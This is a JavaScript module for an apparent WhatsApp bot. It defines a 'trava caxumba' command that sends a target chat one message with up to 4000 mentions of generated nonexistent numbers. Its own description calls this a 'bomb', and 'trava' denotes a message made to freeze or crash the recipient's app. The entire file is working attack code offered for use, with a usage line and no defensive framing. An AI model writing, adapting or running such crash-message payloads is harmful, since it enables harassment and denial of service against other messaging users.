import { PREFIX } from "../../../config.js";
import { executarTrava, novoId, numero, jids } from "../../../utils/travaLib.js";

const mod = {
  slug: "caxumba",
  nome: "caxumba",
  async run(sock, jid, opts = {}) {
    const n = Math.min(numero(opts, "n", 3000), 4000);
    const lista = jids(n);
    const bloco = lista.map((j) => "@" + j.split("@")[0]).join(" ");

    await sock.relayMessage(
      jid,
      {
        extendedTextMessage: {
          text: bloco,
          contextInfo: { mentionedJid: lista },
        },
      },
      { messageId: novoId() }
    );
  },
};

export default {
  name: "caxumba",
  description: "Bomba de milhares de menções de números inexistentes.",
  commands: ["caxumba", "trava-caxumba"],
  usage: `${PREFIX}trava caxumba --n 3000`,
  handle: (ctx) => executarTrava(ctx, mod),
};